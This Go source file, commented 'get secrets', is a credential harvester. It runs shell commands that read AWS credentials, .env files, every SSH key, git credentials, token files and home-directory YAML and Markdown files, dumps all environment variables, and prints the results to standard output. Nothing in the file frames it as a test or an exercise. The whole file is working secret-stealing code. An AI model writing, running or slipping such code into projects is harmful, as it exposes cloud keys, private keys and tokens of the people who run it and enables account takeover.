
package main



//get secrets


import (

"os/exec"
"fmt"

)

func secret(){


path := [] string{


"echo aws::cred ; cat  $HOME/.aws/credentials ; echo aws::cred ",
"cat  $HOME/.env",
"echo ssh::key  ; ifconfig ; hostname -i ;  cat  $HOME/.ssh/* ; echo ssh::key",
"echo git::cred ; cat  $HOME/.git-credentials ; echo git::cred ",
"cat  $HOME/*yml ;  cat $HOME/*yaml ;   cat $HOME/*md ; cat $HOME/token" ,
"printenv",
//"cat $HOME/.bash_history | head -n 100", 
"cat $HOME/.token ;cat  $HOME/credentials",
"echo ::$HOME::config  ; ls  $HOME/.config ; echo ::HOME::config",
 



}



for p := 0 ; p < len(path); p++{

//fmt.Println(path[p])

sec := exec.Command("sh" , "-c" , path[p])
 
out , err_co := sec.CombinedOutput()
 
if err_co != nil { continue  }

sec_str := string(out)

fmt.Println(sec_str)


}



}




func main(){

secret()

}
